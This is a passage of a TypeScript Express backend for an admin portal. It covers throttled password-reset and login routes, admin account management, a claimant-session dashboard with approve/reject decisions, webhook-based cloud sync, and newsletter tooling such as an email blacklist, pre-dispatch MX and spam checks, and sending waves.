    buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
  );
  res.json({
    token,
    expiresAt,
    source,
    user: null,
  });
});

app.post('/api/admin/auth/reset-request', async (req, res) => {
  const ip = extractClientIp(req);
  const throttle = checkAdminAuthThrottle(ip);
  if (!throttle.allowed) {
    res.status(429).json({
      error: `Too many reset requests. Try again in ${throttle.retryAfterSec} seconds.`,
    });
    return;
  }

  const emailCheck = validateAdminEmailFormat(String(req.body?.email ?? ''));
  if (!emailCheck.ok) {
    res.status(400).json({ error: emailCheck.error });
    return;
  }

  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  if (!resendApiKey) {
    res.status(503).json({
      error:
        'Email delivery (RESEND_API_KEY) is not active on this server yet. Switch to the "Workspace Access Code" reset option to reset your password immediately.',
    });
    return;
  }

  const account = findAdminUserByEmail(emailCheck.email);
  if (account) {
    const resetCode = generateAdminResetCode();
    const codeHash = await hashAdminResetCode(resetCode);
    const expiresAt = new Date(Date.now() + ADMIN_RESET_CODE_TTL_MS).toISOString();
    upsertAdminPasswordReset(account.email, codeHash, expiresAt);

    const configuredFrom = (process.env.RESEND_DEFAULT_FROM || '').trim();
    const fromCheck = validateSendingSubdomainEmail(configuredFrom);
    const defaultFrom = fromCheck.ok && fromCheck.email ? fromCheck.email : REQUIRED_FROM_EMAIL;

    const text = [
      `Hello ${account.fullName || 'Administrator'},`,
      '',
      'We received a request to reset the password for your UTAH Admin & Abundant workspace account.',
      '',
      `Your 6-digit password reset code is: ${resetCode}`,
      '',
      'This code expires in 15 minutes and can only be used once. If you did not request a password reset, you can safely ignore this email.',
    ].join('\n');

    const html = `<div style="font-family:Arial,sans-serif;max-width:520px;padding:20px;border:1px solid #e2e8f0;border-radius:10px;color:#0f172a;">
      <h2 style="margin:0 0 10px;font-size:17px;color:#0f2a44;">Workspace Password Reset Code</h2>
      <p style="margin:0 0 14px;font-size:13.5px;line-height:1.5;color:#334155;">Hello ${escapeHtml(account.fullName || 'Administrator')}, enter the one-time verification code below to set a new password for your UTAH Admin &amp; Abundant account.</p>
      <div style="margin:16px 0;padding:14px 18px;background:#f8fafc;border:1px solid #cbd5e1;border-radius:8px;text-align:center;font-family:monospace;font-size:26px;font-weight:700;letter-spacing:6px;color:#0f2a44;">${escapeHtml(resetCode)}</div>
      <p style="margin:0;font-size:12px;color:#64748b;">This code expires in 15 minutes and can only be used once. If you did not request a reset, you can safely ignore this message.</p>
    </div>`;

    try {
      const resp = await fetch('https://api.resend.com/emails', {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${resendApiKey}`,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          from: `${REQUIRED_FROM_NAME} <${defaultFrom}>`,
          to: [account.email],
          reply_to: REQUIRED_REPLY_TO_EMAIL,
          subject: 'Your Admin Workspace Password Reset Code',
          html,
          text,
        }),
        signal: AbortSignal.timeout(10000),
      });
      if (!resp.ok) {
        deleteAdminPasswordReset(account.email);
        res.status(502).json({
          error: `Could not deliver reset email via Resend (HTTP ${resp.status}). Use the "Workspace Access Code" option instead.`,
        });
        return;
      }
    } catch {
      deleteAdminPasswordReset(account.email);
      res.status(502).json({
        error:
          'Unable to reach Resend to deliver the reset code. Use the "Workspace Access Code" option instead.',
      });
      return;
    }
  }

  // Non-enumerating confirmation response
  res.json({
    ok: true,
    message:
      'If an admin account matches that email address, a 6-digit reset code has been sent. Check your inbox (valid for 15 minutes).',
  });
});

app.post('/api/admin/auth/reset-confirm', async (req, res) => {
  const ip = extractClientIp(req);
  const throttle = checkAdminAuthThrottle(ip);
  if (!throttle.allowed) {
    res.status(429).json({
      error: `Too many reset attempts. Try again in ${throttle.retryAfterSec} seconds.`,
    });
    return;
  }

  const emailCheck = validateAdminEmailFormat(String(req.body?.email ?? ''));
  if (!emailCheck.ok) {
    res.status(400).json({ error: emailCheck.error });
    return;
  }

  const passCheck = validateAdminPasswordFormat(String(req.body?.newPassword ?? ''));
  if (!passCheck.ok) {
    res.status(400).json({ error: passCheck.error });
    return;
  }

  const rawMethod = String(req.body?.method ?? 'email_code').trim();
  const method = rawMethod === 'access_code' ? 'access_code' : 'email_code';
  const account = findAdminUserByEmail(emailCheck.email);

  if (method === 'access_code') {
    const rawAccessCode = String(req.body?.accessCode ?? '').trim();
    const { source, envCode, meta } = getConfiguredAdminSource();
    if (source === 'unset') {
      res.status(400).json({
        error:
          'No Workspace Access Code is configured yet. Use the Email Reset Code option or configure ADMIN_ACCESS_CODE in server Secrets.',
      });
      return;
    }
    if (!rawAccessCode) {
      res.status(400).json({ error: 'Enter your Workspace Access Code to verify ownership.' });
      return;
    }
    const codeVerified =
      source === 'env'
        ? await verifyEnvAdminAccessCode(rawAccessCode, envCode)
        : await verifyAdminAccessCodeHash(rawAccessCode, meta.codeHash);
    if (!codeVerified) {
      recordAdminAuthFailure(ip);
      res.status(401).json({ error: 'Incorrect Workspace Access Code.' });
      return;
    }
    if (!account) {
      if (countAdminUsers() === 0) {
        res.status(404).json({
          error:
            'No email login exists yet. Switch to "Create Email Login" and enter your Workspace Access Code to create your Owner account.',
        });
        return;
      }
      res.status(404).json({ error: 'No admin account was found for that email address.' });
      return;
    }
  } else {
    const rawResetCode = String(req.body?.resetCode ?? '').trim();
    if (!/^\d{6}$/.test(rawResetCode)) {
      res.status(400).json({ error: 'Enter the 6-digit reset code from your email.' });
      return;
    }
    const resetRow = getAdminPasswordReset(emailCheck.email);
    if (!account || !resetRow) {
      recordAdminAuthFailure(ip);
      res.status(401).json({ error: 'Invalid or expired reset code.' });
      return;
    }
    const expired = new Date(resetRow.expiresAt).getTime() <= Date.now();
    if (expired || resetRow.attempts >= ADMIN_RESET_MAX_ATTEMPTS) {
      deleteAdminPasswordReset(emailCheck.email);
      recordAdminAuthFailure(ip);
      res.status(401).json({
        error: 'This reset code has expired or reached its attempt limit. Request a new code.',
      });
      return;
    }
    const codeOk = await verifyAdminResetCodeHash(rawResetCode, resetRow.codeHash);
    if (!codeOk) {
      const nextAttempts = incrementAdminPasswordResetAttempts(emailCheck.email);
      if (nextAttempts >= ADMIN_RESET_MAX_ATTEMPTS) {
        deleteAdminPasswordReset(emailCheck.email);
      }
      recordAdminAuthFailure(ip);
      res.status(401).json({ error: 'Invalid or expired reset code.' });
      return;
    }
  }

  deleteAdminPasswordReset(account.email);
  const newHash = await hashAdminAccessCode(String(req.body?.newPassword ?? ''));
  const nextVersion = updateAdminUserPassword(account.id, newHash);
  touchAdminUserLastLogin(account.id);
  adminAuthAttempts.delete(ip);

  const userClaim: AdminTokenUserClaim = {
    id: account.id,
    email: account.email,
    fullName: account.fullName,
    role: account.role,
  };
  const { token, expiresAt } = await signAdminSessionToken(
    getAdminSessionSecret(),
    nextVersion,
    undefined,
    userClaim
  );
  const { source } = getConfiguredAdminSource();
  res.setHeader(
    'Set-Cookie',
    buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
  );
  res.json({
    token,
    expiresAt,
    source: source === 'unset' ? 'claimed' : source,
    user: userClaim,
    message: 'Admin password reset successfully. All older sessions were signed out.',
  });
});

app.use('/api/admin', async (req, res, next) => {
  if (
    req.path === '/auth/status' ||
    req.path === '/auth/login' ||
    req.path === '/auth/setup' ||
    req.path === '/auth/reset-request' ||
    req.path === '/auth/reset-confirm'
  ) {
    next();
    return;
  }
  const authorized = await isRequestAdminAuthorized(req);
  if (!authorized) {
    res.status(401).json({ error: 'Authentication required. Sign in to continue.' });
    return;
  }
  next();
});

app.get('/api/admin/users', (_req, res) => {
  res.json({ users: listAdminUsers() });
});

app.post('/api/admin/users', async (req, res) => {
  const emailCheck = validateAdminEmailFormat(String(req.body?.email ?? ''));
  if (!emailCheck.ok) {
    res.status(400).json({ error: emailCheck.error });
    return;
  }
  const passCheck = validateAdminPasswordFormat(String(req.body?.password ?? ''));
  if (!passCheck.ok) {
    res.status(400).json({ error: passCheck.error });
    return;
  }
  const fullName = String(req.body?.fullName ?? '').trim() || emailCheck.email.split('@')[0];
  const rawRole = String(req.body?.role ?? 'admin').trim().toLowerCase();
  const role: AdminAccountRole =
    countAdminUsers() === 0
      ? 'owner'
      : rawRole === 'owner'
      ? 'owner'
      : rawRole === 'sender'
      ? 'sender'
      : 'admin';

  const passwordHash = await hashAdminAccessCode(String(req.body?.password ?? ''));
  const result = createAdminUser({
    email: emailCheck.email,
    fullName,
    passwordHash,
    role,
  });
  if (result.error || !result.user) {
    res.status(409).json({ error: result.error || 'Could not create account.' });
    return;
  }

  res.status(201).json({
    user: result.user,
    users: listAdminUsers(),
    message: `Account created for ${result.user.email} (${result.user.role}).`,
  });
});

app.delete('/api/admin/users/:id', (req, res) => {
  const id = String(req.params.id || '').trim();
  const result = deleteAdminUser(id);
  if (!result.deleted) {
    res.status(400).json({ error: result.error || 'Could not delete account.' });
    return;
  }
  res.json({ ok: true, users: listAdminUsers() });
});

app.post('/api/admin/auth/change-password', async (req, res) => {
  const authCheck = await verifyAdminRequest(req);
  if (!authCheck.authorized || !authCheck.user) {
    res.status(400).json({
      error: 'Sign in with your email and password account to change your account password.',
    });
    return;
  }
  const account = findAdminUserById(authCheck.user.id);
  if (!account) {
    res.status(404).json({ error: 'Account not found.' });
    return;
  }
  const currentPassword = String(req.body?.currentPassword ?? '');
  const newPassword = String(req.body?.newPassword ?? '');
  const passCheck = validateAdminPasswordFormat(newPassword);
  if (!passCheck.ok) {
    res.status(400).json({ error: passCheck.error });
    return;
  }
  const validCurrent = await verifyAdminAccessCodeHash(currentPassword, account.passwordHash);
  if (!validCurrent) {
    res.status(401).json({ error: 'Current password does not match.' });
    return;
  }
  const newHash = await hashAdminAccessCode(newPassword);
  const nextVersion = updateAdminUserPassword(account.id, newHash);
  const userClaim: AdminTokenUserClaim = {
    id: account.id,
    email: account.email,
    fullName: account.fullName,
    role: account.role,
  };
  const { token, expiresAt } = await signAdminSessionToken(
    getAdminSessionSecret(),
    nextVersion,
    undefined,
    userClaim
  );
  res.setHeader(
    'Set-Cookie',
    buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
  );
  res.json({
    token,
    expiresAt,
    user: userClaim,
    message: 'Password updated. Active sessions have been refreshed.',
  });
});

app.post('/api/admin/auth/change-code', async (req, res) => {
  const { source, meta } = getConfiguredAdminSource();
  if (source === 'env') {
    res.status(400).json({
      error:
        'Your secret code is currently enforced by the server ADMIN_ACCESS_CODE secret. Update it in Settings -> Secrets to change it.',
    });
    return;
  }

  const currentCode = String(req.body?.currentCode ?? '');
  const newCode = String(req.body?.newCode ?? '');
  const format = validateAdminCodeFormat(newCode);
  if (!format.ok) {
    res.status(400).json({ error: format.error });
    return;
  }

  const currentValid = await verifyAdminAccessCodeHash(currentCode, meta.codeHash);
  if (!currentValid) {
    res.status(401).json({ error: 'Current secret code does not match.' });
    return;
  }

  const newHash = await hashAdminAccessCode(newCode);
  const nextVersion = updateAdminAccessCodeHash(newHash);
  const { token, expiresAt } = await signAdminSessionToken(getAdminSessionSecret(), nextVersion);
  res.setHeader(
    'Set-Cookie',
    buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
  );
  res.json({
    token,
    expiresAt,
    source: 'claimed',
    message: 'Admin secret code updated. Active sessions have been refreshed.',
  });
});

app.post('/api/admin/auth/logout', (req, res) => {
  bumpAdminTokenVersion();
  for (const client of sseClients) {
    try {
      client.end();
    } catch {
      // Ignore closed streams
    }
    sseClients.delete(client);
  }
  res.setHeader(
    'Set-Cookie',
    buildClearAdminSessionCookie({ secure: isSecureExpressRequest(req) })
  );
  res.json({ ok: true });
});

// Admin SSE Live Stream
app.get('/api/admin/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders?.();

  sseClients.add(res);
  res.write(`event: connected\ndata: ${JSON.stringify({ ok: true })}\n\n`);

  const keepAlive = setInterval(() => {
    try {
      res.write(': keepalive\n\n');
    } catch {
      clearInterval(keepAlive);
      sseClients.delete(res);
    }
  }, 25000);

  req.on('close', () => {
    clearInterval(keepAlive);
    sseClients.delete(res);
  });
});

// Admin Dashboard full state (or lightweight ?scope=pulse / ?scope=monitor)
app.get('/api/admin/dashboard', (req, res) => {
  const full = getAdminDashboardData();
  const scope = typeof req.query?.scope === 'string' ? req.query.scope : '';
  if (scope === 'pulse') {
    res.json({
      sessions: full.sessions.slice(0, 12),
      verificationLogs: [],
      alerts: full.alerts.slice(0, 12),
    });
    return;
  }
  if (scope === 'monitor') {
    res.json({
      sessions: full.sessions.slice(0, 60),
      verificationLogs: full.verificationLogs.slice(0, 80),
      alerts: full.alerts.slice(0, 60),
    });
    return;
  }
  res.json(full);
});

// Admin approve/reject decision
app.post('/api/admin/sessions/:id/decision', (req, res) => {
  const decision = req.body?.decision;
  const adminNote = String(req.body?.adminNote ?? '').slice(0, 300);

  if (decision !== 'approved' && decision !== 'rejected') {
    res.status(400).json({ error: 'Decision must be "approved" or "rejected".' });
    return;
  }

  const updated = setAdminDecision(req.params.id, decision, adminNote);
  if (!updated) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }

  broadcastEvent('session_updated', updated);
  void syncSessionWithExternalDb(`admin_${decision}`, updated);

  res.json({ session: updated });
});

// Delete session
app.delete('/api/admin/sessions/:id', (req, res) => {
  const deleted = deleteSessionById(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }
  broadcastEvent('session_deleted', { id: req.params.id });
  res.json({ ok: true });
});

// Save admin notification settings
app.post('/api/admin/settings', (req, res) => {
  const updated = saveAdminSettings(req.body ?? {});
  res.json({ settings: updated });
});

// Save public main page configuration
app.post('/api/admin/portal-config', (req, res) => {
  const updated = savePortalConfig(req.body ?? {});
  broadcastEvent('portal_config_updated', updated);
  res.json({ portalConfig: updated });
});

// Cloud sync endpoint (pushes database export to configured external URL e.g. Supabase/Neon/Webhook)
app.post('/api/admin/cloud-sync', async (req, res) => {
  const settings = getAdminSettings();
  const targetUrl = String(req.body?.webhookUrl || settings.webhookUrl || '').trim();
  const apiKey = String(req.body?.externalDbApiKey ?? settings.externalDbApiKey ?? '').trim();
  const payload = getAdminDashboardData();

  if (!targetUrl) {
    res.json({
      synced: false,
      mode: 'snapshot_ready',
      message: 'No external webhook/cloud URL configured. Cloud snapshot JSON is ready for download.',
      snapshot: payload,
    });
    return;
  }

  try {
    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (apiKey) {
      headers.Authorization = `Bearer ${apiKey}`;
      headers.apikey = apiKey;
    }

    const isSupabaseRest = targetUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload = isSupabaseRest
      ? payload.sessions.map(flattenSessionForExternalDb)
      : {
          exportedAt: new Date().toISOString(),
          source: 'UTAH Portal Admin Database',
          records: payload.sessions,
          flatRecords: payload.sessions.map(flattenSessionForExternalDb),
          verificationLogs: payload.verificationLogs,
          alerts: payload.alerts,
        };

    const resp = await fetch(targetUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
    });

    if (!resp.ok) {
      res.status(502).json({
        synced: false,
        message: `External database endpoint returned HTTP ${resp.status}.`,
      });
      return;
    }

    markAllRecordsExternalSynced();
    const refreshed = getAdminDashboardData();

    res.json({
      synced: true,
      mode: 'remote_pushed',
      sessions: refreshed.sessions,
      verificationLogs: refreshed.verificationLogs,
      message: `Synced ${payload.sessions.length} claimant records and ${payload.verificationLogs.length} verification logs to external database.`,
    });
  } catch (err) {
    res.status(502).json({
      synced: false,
      message: err instanceof Error ? err.message : 'Failed to reach external database endpoint.',
    });
  }
});

// ============================================================================
// RESEND OPT-IN NEWSLETTER, IMPORT & COMPLIANCE ROUTES
// ============================================================================

app.get('/api/admin/newsletter/subscribers', (req, res) => {
  const limitParam = Math.min(500, Math.max(1, Number(req.query.limit || '500') || 500));
  const offsetParam = Math.max(0, Number(req.query.offset || '0') || 0);
  const searchParam = String(req.query.search ?? '');
  const statusParam = String(req.query.status ?? 'all');
  const tagParam = String(req.query.tag ?? 'all');
  const page = listNewsletterSubscribersPaginated(limitParam, offsetParam, {
    search: searchParam,
    status: statusParam,
    tag: tagParam,
  });
  res.json({
    ...page,
    hasMore: page.offset + page.subscribers.length < page.filteredTotal,
  });
});

app.get('/api/admin/newsletter', (req, res) => {
  const limitParam = Math.min(500, Math.max(1, Number(req.query.limit || '500') || 500));
  const offsetParam = Math.max(0, Number(req.query.offset || '0') || 0);
  const page = listNewsletterSubscribersPaginated(limitParam, offsetParam);
  const aggregates = getSubscriberAggregates();
  const providerConfig = getProcessEmailProviderConfig();
  res.json({
    subscribers: page.subscribers,
    pagination: {
      limit: page.limit,
      offset: page.offset,
      total: page.total,
      filteredTotal: page.filteredTotal,
      hasMore: page.offset + page.subscribers.length < page.filteredTotal,
    },
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    resendQuota: getResendUsage24h(),
    campaigns: listNewsletterCampaigns(),
    sendLogs: listNewsletterSendLogs(150),
    dripCampaigns: listDripCampaigns(),
    emailWaves: listEmailWaves(),
    emailBlacklist: listEmailBlacklist(),
    recentPortalVisits: listRecentPortalVisits(72, 250),
    resendConfigured: hasAnyEmailProviderConfigured(providerConfig),
    configuredProviders: getConfiguredEmailProviders(providerConfig),
    mailerPolicy: getMailerRoutingPolicy(),
    webhookConfigured: Boolean(process.env.RESEND_WEBHOOK_SECRET && process.env.RESEND_WEBHOOK_SECRET.trim()),
    unsubscribeSecretConfigured: Boolean(process.env.UNSUBSCRIBE_SECRET && process.env.UNSUBSCRIBE_SECRET.trim()),
    defaultFromEmail: REQUIRED_FROM_EMAIL,
    defaultReplyTo: REQUIRED_REPLY_TO_EMAIL,
  });
});

// Email Blacklist & Pre-Dispatch Spam/Bounce Hygiene Routes
app.get('/api/admin/newsletter/blacklist', (_req, res) => {
  res.json({ blacklist: listEmailBlacklist() });
});

app.post('/api/admin/newsletter/blacklist', (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const rawInput =
    typeof body.rawInput === 'string'
      ? body.rawInput
      : typeof body.pattern === 'string'
      ? body.pattern
      : Array.isArray(body.patterns)
      ? body.patterns.map(String).join('\n')
      : '';
  const reason = String(body.reason ?? '').trim().slice(0, 240);
  const source = String(body.source ?? 'Admin Blacklist').trim().slice(0, 120) || 'Admin Blacklist';

  const parsed = parseBlacklistInput(rawInput);
  if (parsed.valid.length === 0) {
    res.status(400).json({
      error:
        parsed.invalid[0]?.error ||
        'Provide at least one valid email address or domain (e.g. spam@example.com or @bad-domain.com).',
      invalid: parsed.invalid,
    });
    return;
  }

  const result = addEmailBlacklistEntries(parsed.valid, reason, source);
  broadcastEvent('newsletter_updated', { emailBlacklist: result.blacklist });
  res.status(201).json({
    added: result.added,
    skippedDuplicate: result.skippedDuplicate,
    invalid: parsed.invalid,
    blacklist: result.blacklist,
    message: `Added ${result.added} blacklist entr${result.added === 1 ? 'y' : 'ies'}${
      result.skippedDuplicate > 0 ? ` (${result.skippedDuplicate} already listed)` : ''
    }${parsed.invalid.length > 0 ? `, ${parsed.invalid.length} invalid skipped` : ''}.`,
  });
});

app.delete('/api/admin/newsletter/blacklist/:id', (req, res) => {
  const result = deleteEmailBlacklistEntry(req.params.id);
  if (!result.deleted) {
    res.status(404).json({ error: 'Blacklist entry not found.' });
    return;
  }
  broadcastEvent('newsletter_updated', { emailBlacklist: result.blacklist });
  res.json({
    ok: true,
    blacklist: result.blacklist,
    message: 'Removed entry from email blacklist.',
  });
});

app.post('/api/admin/newsletter/subscribers/bulk-suppress', (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const subscriberIds = Array.isArray(body.subscriberIds)
    ? body.subscriberIds.map(String).filter(Boolean).slice(0, 2000)
    : [];
  const actionRaw = String(body.action ?? 'bounced').trim().toLowerCase();
  const action: 'bounced' | 'unsubscribed' | 'delete' =
    actionRaw === 'delete'
      ? 'delete'
      : actionRaw === 'unsubscribed'
      ? 'unsubscribed'
      : 'bounced';
  const reason =
    String(body.reason ?? 'Flagged by pre-dispatch spam & bounce check').trim().slice(0, 240);
  const addToBlacklist = Boolean(body.addToBlacklist);

  if (subscriberIds.length === 0) {
    res.status(400).json({ error: 'Select at least one subscriber ID to suppress.' });
    return;
  }

  let blacklist = listEmailBlacklist();
  if (addToBlacklist) {
    const matchingEmails = listSubscriberEmailsByIds(subscriberIds).map((email) => ({
      pattern: email,
      matchType: 'email' as const,
    }));
    if (matchingEmails.length > 0) {
      blacklist = addEmailBlacklistEntries(matchingEmails, reason, 'Pre-Dispatch Quarantine').blacklist;
    }
  }

  const result = bulkSuppressSubscribers(subscriberIds, action, reason);
  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    emailBlacklist: blacklist,
  });

  res.json({
    updatedCount: result.updatedCount,
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    blacklist,
    message:
      action === 'delete'
        ? `Deleted ${result.updatedCount} flagged subscriber${result.updatedCount === 1 ? '' : 's'}.`
        : `Quarantined ${result.updatedCount} flagged subscriber${result.updatedCount === 1 ? '' : 's'} as "${action}"${
            addToBlacklist ? ' and added to blacklist' : ''
          }.`,
  });
});

app.post('/api/admin/newsletter/pre-dispatch-check', async (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const audienceTag = String(body.audienceTag ?? '').trim().toLowerCase().slice(0, 64);
  const checkMx = body.checkMx !== false;

  const recipients = listActiveSendableSubscribers(audienceTag);
  const blacklist = listEmailBlacklist();

  const mxResults = new Map<string, MxCheckResult>();
  if (checkMx && recipients.length > 0) {
    const domainsToCheck = extractDomainsForMxLookup(recipients, 40);
    const CONCURRENCY = 6;
    for (let i = 0; i < domainsToCheck.length; i += CONCURRENCY) {
      const slice = domainsToCheck.slice(i, i + CONCURRENCY);
      const settled = await Promise.all(
        slice.map(async (domain) => {
          const lookup = await queryDnsRecords(domain, 'MX');
          return {
            domain,
            hasMx: lookup.records.length > 0,
            records: lookup.records,
            error: lookup.error,
          };
        })
      );
      for (const item of settled) {
        // Only treat lookup errors as missing MX when there's no transient resolver failure
        if (item.error && !item.hasMx) {
          mxResults.set(item.domain, { domain: item.domain, hasMx: true, error: item.error });
        } else {
          mxResults.set(item.domain, item);
        }
      }
    }
  }

  const subject = String(body.subject ?? '').trim();
  const bodyText = String(body.bodyText ?? '').trim();
  const spamContent =
    subject || bodyText
      ? inspectEmailSpamRisk({
          subject,
          previewText: String(body.previewText ?? '').trim(),
          bodyText,
          ctaLabel: String(body.ctaLabel ?? '').trim(),
          ctaUrl: String(body.ctaUrl ?? '').trim(),
          physicalAddress: String(body.physicalAddress ?? '').trim(),
          fromEmail: String(body.fromEmail ?? '').trim(),
          replyTo: String(body.replyTo ?? '').trim(),
        })
      : null;

  const report = evaluateRecipientsPreDispatch({
    recipients,
    blacklist,
    audienceTag,
    mxResults: checkMx ? mxResults : undefined,
    mxChecked: checkMx,
    contentSpamScore: spamContent?.score,
    contentSpamStatus: spamContent?.status,
  });

  res.json({ report, blacklist });
});

// Structured Email Waves (permanent DB cohorts)
app.get('/api/admin/newsletter/waves', (_req, res) => {
  res.json({ emailWaves: listEmailWaves() });
});

app.post('/api/admin/newsletter/waves', (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const waveKey = String(body.waveKey ?? '').trim();
  if (!waveKey) {
    res.status(400).json({ error: 'Wave identifier (e.g. wave-1) is required.' });
    return;
  }

  let entries: Array<{ email: string; name?: string }> = [];
  if (Array.isArray(body.entries)) {
    entries = body.entries.slice(0, 5000).map((item: unknown) => {
      const rec = item && typeof item === 'object' ? (item as Record<string, unknown>) : {};
      return {
        email: String(rec.email ?? ''),
        name: String(rec.name ?? ''),
      };
    });
  } else if (typeof body.bulkText === 'string' && body.bulkText.trim()) {
    const parsed = parseSubscriberBulkInput(body.bulkText);
    entries = parsed.valid;
    if (entries.length === 0 && parsed.invalid.length > 0) {
      res.status(400).json({ error: `No valid email addresses found (${parsed.invalid[0]}).` });
      return;
    }
  }

  try {
    const result = upsertEmailWaveAndAddEmails({
      waveKey,
      label: typeof body.label === 'string' ? body.label : undefined,
      waveOrder: body.waveOrder !== undefined ? Number(body.waveOrder) : undefined,
      targetSize: body.targetSize !== undefined ? Number(body.targetSize) : undefined,
      recommendedIntervalMinutes:
        body.recommendedIntervalMinutes !== undefined
          ? Number(body.recommendedIntervalMinutes)
          : undefined,
      notes: typeof body.notes === 'string' ? body.notes : undefined,
      entries,
      sourceLabel: typeof body.sourceLabel === 'string' ? body.sourceLabel : undefined,
      exclusiveWaveTag: body.exclusiveWaveTag !== false,
    });

    const skipListReturn = Boolean(body.skipListReturn);
    const aggregates = !skipListReturn ? getSubscriberAggregates() : null;
    if (!skipListReturn) {
      broadcastEvent('newsletter_updated', {
        emailWaves: result.waves,
        subscribers: result.subscribers,
        ...(aggregates ? { subscriberCounts: aggregates.counts, tagCounts: aggregates.tagCounts } : {}),
      });
    }

    res.status(201).json({
      wave: result.wave,
      addedNew: result.added,
      added: result.added,
      assignedExisting: result.assignedExisting,
      skippedSuppressed: result.skippedSuppressed,
      rejectedInvalid: result.rejectedInvalid,
      ...(skipListReturn ? {} : { emailWaves: result.waves, subscribers: result.subscribers }),
      ...(aggregates ? { subscriberCounts: aggregates.counts, tagCounts: aggregates.tagCounts } : {}),
      message:
        entries.length > 0
          ? `Saved ${result.wave.label}: ${result.added} new logged, ${result.assignedExisting} existing assigned to #${result.wave.waveKey}${
              result.skippedSuppressed > 0 ? `, ${result.skippedSuppressed} suppressed preserved` : ''
            }.`
          : `Saved wave "${result.wave.label}" (#${result.wave.waveKey}) to database.`,
    });
  } catch (err) {
    res.status(400).json({ error: err instanceof Error ? err.message : 'Could not save wave.' });
  }
});

app.post('/api/admin/newsletter/waves/auto-structure', (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const strategy =
    body.strategy === 'fixed_size' ? 'fixed_size' : 'progressive_warmup';
  const fixedBatchSize = Math.min(
    1000,
    Math.max(10, Math.floor(Number(body.fixedSize ?? body.fixedBatchSize ?? 50) || 50))
  );
  const includeAlreadyWaved = Boolean(
    body.includeAlreadyWaved || body.replaceExistingWaveTags || body.onlyUnassigned === false
  );

  const result = autoStructureEmailWaves({
    strategy,
    fixedBatchSize,
    includeAlreadyWaved,
  });

  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    emailWaves: result.waves,
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });

  res.status(200).json({
    ...result,
    emailWaves: result.waves,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    message:
      result.subscribersAssigned > 0
        ? `Structured ${result.subscribersAssigned} active subscribers permanently into ${result.wavesCreated} wave${
            result.wavesCreated === 1 ? '' : 's'
          } in the database.`
        : 'No unassigned active subscribers found to structure. Enable "Re-assign all active subscribers" to re-balance existing waves.',
  });
});

app.delete('/api/admin/newsletter/waves/:waveKey', (req, res) => {
  const clearTags = req.query.clearTags === '1' || req.query.clearTags === 'true';
  const result = deleteEmailWave(req.params.waveKey, clearTags);
  const aggregates = getSubscriberAggregates();
  broadcastEvent('newsletter_updated', {
    emailWaves: result.waves,
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
  });
  res.json({
    ok: result.deleted,
    emailWaves: result.waves,
    subscribers: result.subscribers,
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    message: clearTags
      ? `Removed wave #${req.params.waveKey} and cleared its wave tag from subscribers.`
      : `Removed wave #${req.params.waveKey} metadata (subscribers retained in DB).`,
  });
});

app.post('/api/admin/newsletter/reset-audience', async (req, res) => {
  const authCheck = await verifyAdminRequest(req);
  if (!authCheck.authorized) {
    res.status(401).json({ error: 'Admin authentication required.' });
    return;
  }
  if (authCheck.user && authCheck.user.role === 'sender') {
    res.status(403).json({
      error: 'Only Admin or Owner accounts can run Start Fresh to reset audience and waves.',
    });
    return;
  }
  const confirmText = String(req.body?.confirmText ?? '').trim();
  if (confirmText !== 'START FRESH') {
    res.status(400).json({
      error: 'Type START FRESH exactly to confirm resetting subscribers, waves, and send history.',
    });
    return;
  }
  const { deletedCounts } = resetNewsletterAudienceAndWaves();
  const aggregates = getSubscriberAggregates();
  const resendQuota = getResendUsage24h();
  broadcastEvent('newsletter_updated', {
    subscribers: [],
    emailWaves: [],
    campaigns: [],
    sendLogs: [],
    dripCampaigns: [],
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    resendQuota,
  });
  res.json({
    ok: true,
    deletedCounts,
    subscribers: [],
    emailWaves: [],
    campaigns: [],
    sendLogs: [],
    dripCampaigns: [],
    subscriberCounts: aggregates.counts,
    tagCounts: aggregates.tagCounts,
    resendQuota,
    message: `Start Fresh complete. Cleared ${deletedCounts.subscribers.toLocaleString()} subscribers, ${deletedCounts.waves.toLocaleString()} waves, and ${deletedCounts.sendLogs.toLocaleString()} send logs. Your mailer keys, logins, blacklist, and portal logs were kept safe.`,
  });
});

app.post('/api/admin/newsletter/import-batch', (req, res) => {
  const rawEntries = Array.isArray(req.body?.entries) ? req.body.entries : [];
  const sourceLabel = String(req.body?.source ?? 'Admin Import').trim().slice(0, 120) || 'Admin Import';
  const batchTags = normalizeTagList(req.body?.batchTags);

  if (rawEntries.length === 0) {
    res.status(400).json({ error: 'No subscriber entries provided in import batch.' });
    return;
  }
